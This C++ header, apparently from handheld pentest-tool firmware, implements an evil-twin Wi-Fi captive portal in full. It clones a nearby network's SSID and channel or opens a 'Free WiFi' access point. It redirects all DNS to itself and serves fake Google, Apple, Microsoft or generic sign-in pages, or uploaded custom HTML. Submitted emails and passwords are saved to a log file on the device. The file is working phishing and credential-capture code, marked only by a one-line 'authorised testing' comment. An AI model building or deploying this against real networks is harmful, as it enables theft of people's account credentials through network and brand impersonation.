// =============================================================================
//  EvilPortalApp.h  -  Evil-twin captive portal with credential capture.
//     Phase 1 (PICK): choose the AP name - an open "Free WiFi" or CLONE a
//                      scanned SSID (evil twin, matched channel).
//     Phase 2 (RUN):  SoftAP + captive DNS + fake login page. 4 built-in
//                      templates, or a 5th "Custom" slot uploaded via the
//                      Web UI (/portal_custom.html). Captures are saved to
//                      /portal.log (survives reboot).
//     Pass a preset SSID to the constructor to skip PICK and launch straight
//     into RUN with that exact name - used by Karma's "launch portal" combo.
//     Authorised testing / own networks only.
// =============================================================================
#pragma once
#include "core/App.h"
#include "ui/UI.h"
#include "core/Storage.h"
#include "WifiCommon.h"
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <LittleFS.h>

class EvilPortalApp : public App {
public:
    explicit EvilPortalApp(const char* presetSsid = nullptr) {
        title = "Evil Portal";
        if (presetSsid && presetSsid[0]) {
            strncpy(_ssid, presetSsid, sizeof(_ssid) - 1);
            _ssid[sizeof(_ssid) - 1] = 0;
            _preset = true;
        }
    }

    void onEnter() override {
        if (_preset) { _preset = false; startAp(true); return; }
        if (_mode == PICK && _n < 0) doScan();
    }
    void onExit()  override { stopAp(); }

    App* tick(Btn b) override {
        if (_mode == PICK) {
            switch (b) {
                case Btn::Back:   return BACK;
                case Btn::Next:   _sel = (_sel+1) % (_n+1); markDirty(); return nullptr;
                case Btn::Alt:    doScan(); return nullptr;
                case Btn::Select: startAp(); return nullptr;
                default: return nullptr;
            }
        }
        // RUN
        if (b == Btn::Back) { stopAp(); _mode = PICK; markDirty(); return nullptr; }
        if (b == Btn::Next) { _tpl = (_tpl+1) % TPL_COUNT; markDirty(); }
        if (b == Btn::Alt)  { _showLast = !_showLast; markDirty(); }
        _dns.processNextRequest();
        _http.handleClient();
        uint8_t n = WiFi.softAPgetStationNum();
        if (n != _clients) { _clients = n; markDirty(); }
        return nullptr;
    }

    void draw() override {
        if (_mode == PICK) { drawPick(); return; }
        const Palette& p = theme();
        UI::clear();
        UI::header("Evil Portal");
        M5.Display.setFont(&fonts::Font0); M5.Display.setTextSize(1);
        M5.Display.setTextDatum(top_left);
        int y = UI::bodyTop() + 2;
        auto row = [&](const char* k, const String& v, uint16_t c) {
            M5.Display.setTextColor(p.textDim, p.bg); M5.Display.drawString(k, 6, y);
            M5.Display.setTextColor(c, p.bg);        M5.Display.drawString(v, 76, y);
            y += 12;
        };
        uint16_t acc = (p.accent == p.bg) ? p.text : p.accent;
        row("SSID", _ssid, acc);
        row("Template", TPL_NAME[_tpl], p.text);
        row("Clients", String(_clients), p.text);
        row("Captured", String(_captures), p.text);
        if (_showLast && _last.length()) {
            M5.Display.setTextColor(p.good == p.bg ? p.text : p.good, p.bg);
            M5.Display.drawString(_last.substring(0, 36), 6, y);
        }
        UI::footer("Tmpl", "Last", "Back");
    }

private:
    enum Mode { PICK, RUN };
    static constexpr int TPL_COUNT = 5;
    static constexpr const char* TPL_NAME[TPL_COUNT] =
        {"Generic", "Google", "Apple", "Microsoft", "Custom"};
    static constexpr const char* CUSTOM_PATH = "/portal_custom.html";

    void drawPick() {
        char hdr[28]; snprintf(hdr, sizeof(hdr), "Portal SSID (%d)", _n < 0 ? 0 : _n);
        UI::header(hdr);
        UI::listIco((_n < 0 ? 0 : _n) + 1, _sel, [this](int i){
            static char r[40];
            if (i == 0) return (const char*)"[ Open: Free WiFi ]";
            snprintf(r, sizeof(r), "Clone: %.12s", _ap[i-1].ssid);
            return (const char*)r;
        }, [](int i){ return i==0 ? Ico::Wifi : Ico::Skull; });
        UI::footer("Next", "Start", "Rescan");
    }

    void doScan() {
        UI::banner("Scanning", "pick an SSID...");
        _n = WifiCtl::scan(_ap, MAX_SCAN_RESULTS);
        _sel = 0; markDirty();
    }

    void startAp(bool usePreset = false) {
        uint8_t ch = 1;
        if (!usePreset) {
            if (_sel == 0) { strncpy(_ssid, "Free WiFi", sizeof(_ssid)); }
            else { strncpy(_ssid, _ap[_sel-1].ssid, sizeof(_ssid)); ch = _ap[_sel-1].channel; }
            _ssid[sizeof(_ssid)-1] = 0;
        }

        WiFi.mode(WIFI_AP);
        WiFi.softAP(_ssid, nullptr, ch, 0, 8);
        _dns.start(53, "*", WiFi.softAPIP());
        setupRoutes();
        _http.begin();
        _captures = 0; _clients = 0; _mode = RUN;
        markDirty();
    }

    void stopAp() {
        if (_mode != RUN) return;
        _http.close(); _dns.stop();
        WiFi.softAPdisconnect(true); WiFi.mode(WIFI_OFF);
    }

    void setupRoutes() {
        auto portal = [this]() {
            if (_tpl == 4) {                      // Custom: stream the uploaded file
                File f = LittleFS.open(CUSTOM_PATH, FILE_READ);
                if (f) { _http.streamFile(f, "text/html"); f.close(); return; }
                _http.send(200, "text/html",
                    "<h2>No custom portal uploaded yet</h2>"
                    "<p>Upload an HTML file from the Web UI "
                    "(form posting to /login with email/password fields).</p>");
                return;
            }
            _http.send(200, "text/html", page());
        };
        _http.on("/", portal);
        _http.on("/login", HTTP_POST, [this]() {
            String u = _http.arg("email"); if (!u.length()) u = _http.arg("user");
            String pw = _http.arg("password");
            if (u.length() || pw.length()) {
                _captures++; _last = u + " / " + pw;
                Storage::appendLine("/portal.log",
                    String(_ssid) + " | " + u + " | " + pw);
                markDirty();
            }
            _http.sendHeader("Location", "/", true);
            _http.send(302, "text/plain", "");
        });
        _http.onNotFound(portal);
    }

    String page() {
        const char* t; const char* sub; const char* ac;
        switch (_tpl) {
            case 1: t="Google";    sub="Sign in to continue";     ac="#1a73e8"; break;
            case 2: t="Apple ID";  sub="Sign in to your account"; ac="#000000"; break;
            case 3: t="Microsoft"; sub="Sign in";                 ac="#0067b8"; break;
            default:t="WiFi Login";sub="Sign in to access the internet"; ac="#2d9d5c"; break;
        }
        String h; h.reserve(900);
        h += F("<!doctype html><html><head><meta name=viewport "
               "content='width=device-width,initial-scale=1'><title>Sign in</title><style>"
               "body{font-family:Segoe UI,Arial;background:#f2f2f2;margin:0}"
               ".c{max-width:360px;margin:52px auto;background:#fff;padding:30px;"
               "border-radius:12px;box-shadow:0 2px 16px rgba(0,0,0,.12)}"
               "h2{margin:0 0 4px}p{color:#666;margin:0 0 18px;font-size:14px}"
               "input{width:100%;padding:12px;margin:8px 0;border:1px solid #ccc;"
               "border-radius:8px;box-sizing:border-box}"
               "button{width:100%;padding:12px;color:#fff;border:0;border-radius:8px;"
               "font-size:15px;margin-top:10px;background:");
        h += ac; h += F("}</style></head><body><div class=c><h2>");
        h += t; h += F("</h2><p>"); h += sub;
        h += F("</p><form action='/login' method='post'>"
               "<input name=email type=text placeholder='Email or phone' required>"
               "<input name=password type=password placeholder='Password' required>"
               "<button type=submit>Sign in</button></form></div></body></html>");
        return h;
    }

    WebServer  _http{80};
    DNSServer  _dns;
    ApInfo     _ap[MAX_SCAN_RESULTS];
    char       _ssid[33] = "Free WiFi";
    int        _n = -1, _sel = 0, _tpl = 0;
    Mode       _mode = PICK;
    uint32_t   _captures = 0;
    uint8_t    _clients  = 0;
    bool       _showLast = false;
    bool       _preset   = false;
    String     _last;
};
